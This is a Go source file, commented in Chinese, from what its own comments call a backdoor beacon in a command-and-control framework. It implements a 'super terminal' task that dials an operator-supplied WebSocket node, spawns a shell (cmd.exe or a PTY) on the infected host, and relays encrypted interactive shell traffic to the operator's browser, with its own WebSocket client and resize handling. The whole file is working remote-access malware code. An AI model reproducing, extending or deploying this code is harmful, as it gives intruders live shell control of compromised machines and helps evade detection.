package main

import (
	"bufio"
	"crypto/rand"
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log"
	"net"
	"net/url"
	"runtime/debug"
	"strconv"
	"strings"
	"sync"
	"time"

	"xuantong/tcpproto"
)

// 超级终端（0xB3）的后门侧实现。
//
// 终端面**不经过本后门的控制面**：收到 0xB3 后按内容直连独立终端节点
// （pty_worker）的 WebSocket，字节流走「后门 ↔ pty_worker ↔ 浏览器」，
// 不经监听器、不经 master。
//
// 线上格式（与平台 pkg/crypto / internal/ptyworker/pty 一致，见
// sdk/spec/beacon-development.md §7）：
//
//	ws 地址 + "?type=t&key=<32位hex会话密钥>"
//	首帧：v3 加密的能力声明帧（明文 XVB3CAP|3，AAD 方向 req）
//	之后：双向 v3 加密文本帧；AAD 分别为 vb3|req|<指纹> / vb3|rsp|<指纹>
//
// 终端会话是**长驻**的：0xB3 的任务结果只回「会话已建立」，字节流由后台
// 协程搬运，直到浏览器侧或终端节点关闭连接。
const (
	// terminalDialTimeout 是连接终端节点的建连超时。
	terminalDialTimeout = 10 * time.Second
	// terminalIOTimeout 是单帧写出的超时：对端不读时不能把会话协程挂死。
	terminalIOTimeout = 30 * time.Second
	// terminalMaxMessage 是单帧上限（终端输入输出都是小片段；防御异常对端）。
	terminalMaxMessage = 1 << 20
	// terminalResizePrefix 是终端节点用 WS Ping 载荷下发窗口尺寸的前缀。
	terminalResizePrefix = "vbpty1:resize:"
	// terminalResizeHello 是后门声明支持窗口尺寸调整的 Ping 载荷。
	terminalResizeHello = "vbpty1:hello:resize"
)

// executeTerminal 处理 0xB3：校验内容 → 连终端节点 → 拉起 shell → 后台搬运。
//
// 返回结果只描述「会话是否建立」；失败原因只描述阶段（网络 / 凭据 / 程序），
// 会话密钥与 ws 地址都不回显（凭据卫生）。
func (b *beacon) executeTerminal(task tcpproto.Task) (res tcpproto.Result) {
	res = tcpproto.Result{
		TaskID: task.ID, Token: task.Token, Status: tcpproto.StatusOK,
		Sleep: uint16(b.sleepSeconds()),
	}
	spec, err := tcpproto.ParseTerminal(string(task.Content))
	if err != nil {
		return failed(res, err)
	}
	sess, err := newTerminalSession(spec)
	if err != nil {
		return failed(res, err)
	}
	go sess.run()
	res.Output = []byte("超级终端会话已建立（" + spec.Exec + "）")
	return res
}

// terminalShell 是终端 shell 的抽象：Windows 用管道承载 cmd.exe，Linux 用
// 真实 PTY。宿主只负责搬运字节与回显，行缓冲 / 编码等平台差异在各自实现里。
type terminalShell interface {
	// WriteInput 把一条操作员输入交给 shell。
	WriteInput(plain string) error
	// Output 读一段 shell 输出；会话结束时返回错误。
	Output() ([]byte, error)
	// EchoInput 表示宿主是否需要把输入回显给浏览器（真 PTY 自己回显）。
	EchoInput() bool
	// SupportsResize 表示是否支持窗口尺寸调整（WS Ping 载荷下发）。
	SupportsResize() bool
	// Resize 调整终端窗口尺寸。
	Resize(cols, rows int) bool
	// Close 结束 shell 进程并释放句柄。
	Close()
}

// terminalSession 是一条运行中的终端会话。
type terminalSession struct {
	ws    *terminalWS
	key   []byte
	shell terminalShell
	once  sync.Once
}

// newTerminalSession 连接终端节点、声明 v3 能力、拉起 shell。
func newTerminalSession(spec tcpproto.Terminal) (*terminalSession, error) {
	key, err := tcpproto.TerminalFrameKey(spec.KeyHex)
	if err != nil {
		return nil, err
	}
	ws, err := dialTerminalWS(spec.WSAddr, spec.KeyHex)
	if err != nil {
		return nil, err
	}
	// 能力声明帧必须是最先发出的数据帧：终端节点收到合法的 v3 声明后才切到
	// v3 回帧；只发声明不切换、或先发数据再发声明，都会让两端格式错位。
	capFrame, err := tcpproto.SealTerminal(tcpproto.TerminalCapabilityPlain(), key,
		tcpproto.TerminalDirectionRequest)
	if err != nil {
		ws.close()
		return nil, fmt.Errorf("加密终端能力声明失败：%w", err)
	}
	if err := ws.writeText(capFrame); err != nil {
		ws.close()
		return nil, fmt.Errorf("发送终端能力声明失败：%w", err)
	}
	shell, err := newTerminalShell(spec.Exec)
	if err != nil {
		ws.close()
		return nil, fmt.Errorf("拉起终端程序失败：%w", err)
	}
	sess := &terminalSession{ws: ws, key: key, shell: shell}
	ws.onPing = sess.handlePing
	if shell.SupportsResize() {
		// 声明支持窗口尺寸调整：终端节点收到后才用 Ping 下发 resize 载荷。
		_ = ws.writeControl(wsOpPing, []byte(terminalResizeHello))
	}
	return sess, nil
}

// run 双向搬运终端字节流直到任一端结束。调用方以独立协程运行。
func (s *terminalSession) run() {
	defer func() {
		if p := recover(); p != nil {
			log.Printf("终端会话 panic：%v\n%s", p, debug.Stack())
		}
		s.close()
	}()
	errCh := make(chan error, 2)
	go func() { errCh <- s.readLoop() }()
	go func() { errCh <- s.outputLoop() }()
	err := <-errCh
	if err != nil && !errors.Is(err, io.EOF) && !isTerminalClosedErr(err) {
		log.Printf("终端会话结束：%v", err)
	}
}

// readLoop 收终端节点的输入帧 → 交给 shell（按需回显）。
func (s *terminalSession) readLoop() error {
	for {
		payload, err := s.ws.readText()
		if err != nil {
			return err
		}
		plain, ok := tcpproto.OpenTerminal(payload, s.key, tcpproto.TerminalDirectionResponse)
		if !ok {
			// 认证失败：不能把字节当终端输入投递（可能是串了会话/被篡改）。
			return errors.New("终端节点回帧认证失败（会话密钥不匹配）")
		}
		if err := s.shell.WriteInput(plain); err != nil {
			return err
		}
		if s.shell.EchoInput() {
			echo, err := tcpproto.SealTerminal(plain, s.key, tcpproto.TerminalDirectionRequest)
			if err != nil {
				return err
			}
			if err := s.ws.writeText(echo); err != nil {
				return err
			}
		}
	}
}

// outputLoop 读 shell 输出 → 加密后发终端节点。
func (s *terminalSession) outputLoop() error {
	for {
		data, err := s.shell.Output()
		if err != nil {
			return err
		}
		if len(data) == 0 {
			continue
		}
		frame, encErr := tcpproto.SealTerminal(string(data), s.key, tcpproto.TerminalDirectionRequest)
		if encErr != nil {
			return encErr
		}
		if err := s.ws.writeText(frame); err != nil {
			return err
		}
	}
}

// handlePing 处理终端节点用 Ping 载荷下发的窗口尺寸（浏览器 resize）。
func (s *terminalSession) handlePing(appData string) {
	if !strings.HasPrefix(appData, terminalResizePrefix) {
		return
	}
	parts := strings.Split(strings.TrimPrefix(appData, terminalResizePrefix), ":")
	if len(parts) != 2 {
		return
	}
	cols, errC := strconv.Atoi(parts[0])
	rows, errR := strconv.Atoi(parts[1])
	if errC != nil || errR != nil || cols <= 0 || rows <= 0 || cols > 1000 || rows > 1000 {
		return
	}
	s.shell.Resize(cols, rows)
}

// close 结束会话（幂等）：先关 shell 让阻塞读返回，再关 WebSocket。
func (s *terminalSession) close() {
	s.once.Do(func() {
		s.shell.Close()
		s.ws.close()
	})
}

// isTerminalClosedErr 判断错误是否只是「对端正常关闭」。
func isTerminalClosedErr(err error) bool {
	if err == nil {
		return true
	}
	if errors.Is(err, net.ErrClosed) || errors.Is(err, io.ErrUnexpectedEOF) {
		return true
	}
	msg := err.Error()
	return strings.Contains(msg, "use of closed network connection") ||
		strings.Contains(msg, "connection reset by peer") ||
		strings.Contains(msg, "WS 连接已关闭")
}

// terminalWS 是终端面专用的最小 WebSocket 客户端。
//
// 与文件面（pluginfs.go 的 fsClient）分开实现：终端面收发的是**文本帧**，
// 需要按 Ping 载荷回 Pong（窗口尺寸/半开检测），且连接地址来自任务内容
// （任意 host:port + 路径），不能假定固定路由前缀。
type terminalWS struct {
	conn    net.Conn
	br      *bufio.Reader
	writeMu sync.Mutex
	// onPing 在收到 Ping 时回调（用于窗口尺寸），回调后由本层回 Pong。
	onPing func(appData string)
}

// dialTerminalWS 连接终端节点：`ws://host:port/<路由>?type=t&key=<会话密钥>`。
//
// 只支持明文 ws://（与平台一致）；wss:// 需要 TLS 终端节点，本后门未实现，
// 明确报错而不是静默降级——静默用明文连一个 TLS 端口只会得到难懂的握手错误。
func dialTerminalWS(wsAddr, keyHex string) (*terminalWS, error) {
	u, err := url.Parse(strings.TrimSpace(wsAddr))
	if err != nil {
		return nil, fmt.Errorf("终端地址非法：%w", err)
	}
	switch u.Scheme {
	case "ws":
	case "wss":
		return nil, errors.New("不支持 wss 终端地址（本后门只实现明文 ws 终端连接）")
	default:
		return nil, fmt.Errorf("终端地址协议非法：%q", u.Scheme)
	}
	if u.Host == "" {
		return nil, errors.New("终端地址缺少主机部分")
	}
	// 终端节点按查询串反查会话：type=t 表示后门侧，key 是后门侧会话密钥。
	q := u.Query()
	q.Set("type", "t")
	q.Set("key", keyHex)
	u.RawQuery = q.Encode()

	conn, err := net.DialTimeout("tcp", u.Host, terminalDialTimeout)
	if err != nil {
		return nil, fmt.Errorf("连接终端节点 %s 失败：%w", u.Host, err)
	}
	ws := &terminalWS{conn: conn, br: bufio.NewReaderSize(conn, 64<<10)}
	if err := ws.upgrade(u); err != nil {
		conn.Close()
		return nil, err
	}
	return ws, nil
}

// upgrade 完成 WebSocket 握手（校验 101 与 Sec-WebSocket-Accept）。
func (c *terminalWS) upgrade(u *url.URL) error {
	nonce := make([]byte, 16)
	if _, err := rand.Read(nonce); err != nil {
		return err
	}
	keyB64 := base64.StdEncoding.EncodeToString(nonce)
	req := "GET " + u.RequestURI() + " HTTP/1.1\r\n" +
		"Host: " + u.Host + "\r\n" +
		"Upgrade: websocket\r\n" +
		"Connection: Upgrade\r\n" +
		"Sec-WebSocket-Key: " + keyB64 + "\r\n" +
		"Sec-WebSocket-Version: 13\r\n\r\n"
	if err := c.conn.SetWriteDeadline(time.Now().Add(terminalIOTimeout)); err != nil {
		return err
	}
	if _, err := io.WriteString(c.conn, req); err != nil {
		return fmt.Errorf("发送终端 WS 握手失败：%w", err)
	}
	if err := c.conn.SetReadDeadline(time.Now().Add(terminalIOTimeout)); err != nil {
		return err
	}
	statusLine, err := c.br.ReadString('\n')
	if err != nil {
		return fmt.Errorf("读取终端 WS 握手应答失败：%w", err)
	}
	if !strings.Contains(statusLine, "101") {
		// 非 101：把节点回的可读原因带出来（终端节点拒绝时回 {"code":401,"message":...}），
		// 但不回显地址与密钥。
		snippet := statusLine
		body, _ := io.ReadAll(io.LimitReader(c.br, 512))
		if msg := plainTerminalMessage(body); msg != "" {
			snippet = msg
		}
		return fmt.Errorf("终端节点拒绝连接：%s", strings.TrimSpace(snippet))
	}
	wantAccept := wsAccept(keyB64)
	for {
		line, err := c.br.ReadString('\n')
		if err != nil {
			return fmt.Errorf("读取终端 WS 握手头失败：%w", err)
		}
		trimmed := strings.TrimSpace(line)
		if trimmed == "" {
			break
		}
		if name, value, ok := strings.Cut(trimmed, ":"); ok {
			if strings.EqualFold(strings.TrimSpace(name), "Sec-WebSocket-Accept") &&
				strings.TrimSpace(value) != wantAccept {
				return errors.New("终端 WS 握手校验失败（Accept 不匹配）")
			}
		}
	}
	_ = c.conn.SetReadDeadline(time.Time{})
	_ = c.conn.SetWriteDeadline(time.Time{})
	return nil
}

// plainTerminalMessage 从节点明文错误回包里取出可读原因（JSON code/message）。
func plainTerminalMessage(raw []byte) string {
	var e struct {
		Message string `json:"message"`
	}
	if err := json.Unmarshal(raw, &e); err != nil || strings.TrimSpace(e.Message) == "" {
		return ""
	}
	return strings.TrimSpace(e.Message)
}

// writeText 发一条文本帧（客户端帧必须加掩码）。
func (c *terminalWS) writeText(payload string) error {
	return c.writeFrame(wsOpText, []byte(payload))
}

// writeControl 发控制帧（Ping / Pong / Close）。
func (c *terminalWS) writeControl(op byte, payload []byte) error {
	return c.writeFrame(op, payload)
}

// writeFrame 写单个 WS 帧；并发写由 writeMu 串行化（避免两个协程的帧交错）。
func (c *terminalWS) writeFrame(op byte, payload []byte) error {
	if len(payload) > terminalMaxMessage {
		return errors.New("终端 WS 消息超过上限")
	}
	c.writeMu.Lock()
	defer c.writeMu.Unlock()
	if err := c.conn.SetWriteDeadline(time.Now().Add(terminalIOTimeout)); err != nil {
		return err
	}
	head := make([]byte, 0, 14)
	head = append(head, 0x80|op) // FIN + opcode
	switch n := len(payload); {
	case n < 126:
		head = append(head, 0x80|byte(n))
	case n <= 0xffff:
		head = append(head, 0x80|126, byte(n>>8), byte(n))
	default:
		head = append(head, 0x80|127)
		var lb [8]byte
		binary.BigEndian.PutUint64(lb[:], uint64(n))
		head = append(head, lb[:]...)
	}
	var mask [4]byte
	if _, err := rand.Read(mask[:]); err != nil {
		return err
	}
	head = append(head, mask[:]...)
	body := make([]byte, len(payload))
	for i, b := range payload {
		body[i] = b ^ mask[i%4]
	}
	_, err := c.conn.Write(append(head, body...))
	return err
}

// readText 读一条文本消息；Ping 自动回 Pong（并回调 onPing），Pong 丢弃。
func (c *terminalWS) readText() (string, error) {
	var out []byte
	for {
		fin, op, payload, err := c.readFrame()
		if err != nil {
			return "", err
		}
		switch op {
		case wsOpPing:
			if c.onPing != nil {
				c.onPing(string(payload))
			}
			if err := c.writeControl(wsOpPong, payload); err != nil {
				return "", err
			}
			continue
		case wsOpPong:
			continue
		case wsOpClose:
			return "", errors.New("WS 连接已关闭")
		case wsOpText:
			out = append(out, payload...)
		case wsOpContinuation:
			out = append(out, payload...)
		case wsOpBinary:
			return "", errors.New("终端节点返回二进制帧（期望文本）")
		default:
			return "", fmt.Errorf("未知 WS 操作码：0x%x", op)
		}
		if fin {
			if len(out) > terminalMaxMessage {
				return "", errors.New("终端 WS 消息超过上限")
			}
			return string(out), nil
		}
	}
}

// readFrame 读一个 WS 帧（服务端帧不应带掩码；带了也按规范解掉）。
func (c *terminalWS) readFrame() (fin bool, op byte, payload []byte, err error) {
	var b [2]byte
	if _, err = io.ReadFull(c.br, b[:]); err != nil {
		return false, 0, nil, err
	}
	fin = b[0]&0x80 != 0
	op = b[0] & 0x0f
	masked := b[1]&0x80 != 0
	length := int64(b[1] & 0x7f)
	switch length {
	case 126:
		var ext [2]byte
		if _, err = io.ReadFull(c.br, ext[:]); err != nil {
			return false, 0, nil, err
		}
		length = int64(binary.BigEndian.Uint16(ext[:]))
	case 127:
		var ext [8]byte
		if _, err = io.ReadFull(c.br, ext[:]); err != nil {
			return false, 0, nil, err
		}
		length = int64(binary.BigEndian.Uint64(ext[:]))
	}
	if length < 0 || length > terminalMaxMessage {
		return false, 0, nil, errors.New("WS 帧长度超限")
	}
	var mask [4]byte
	if masked {
		if _, err = io.ReadFull(c.br, mask[:]); err != nil {
			return false, 0, nil, err
		}
	}
	payload = make([]byte, length)
	if _, err = io.ReadFull(c.br, payload); err != nil {
		return false, 0, nil, err
	}
	if masked {
		for i := range payload {
			payload[i] ^= mask[i%4]
		}
	}
	return fin, op, payload, nil
}

// close 关闭终端 WS 连接（幂等由调用方保证；这里只尽力发 Close 帧）。
func (c *terminalWS) close() {
	_ = c.writeControl(wsOpClose, nil)
	_ = c.conn.Close()
}
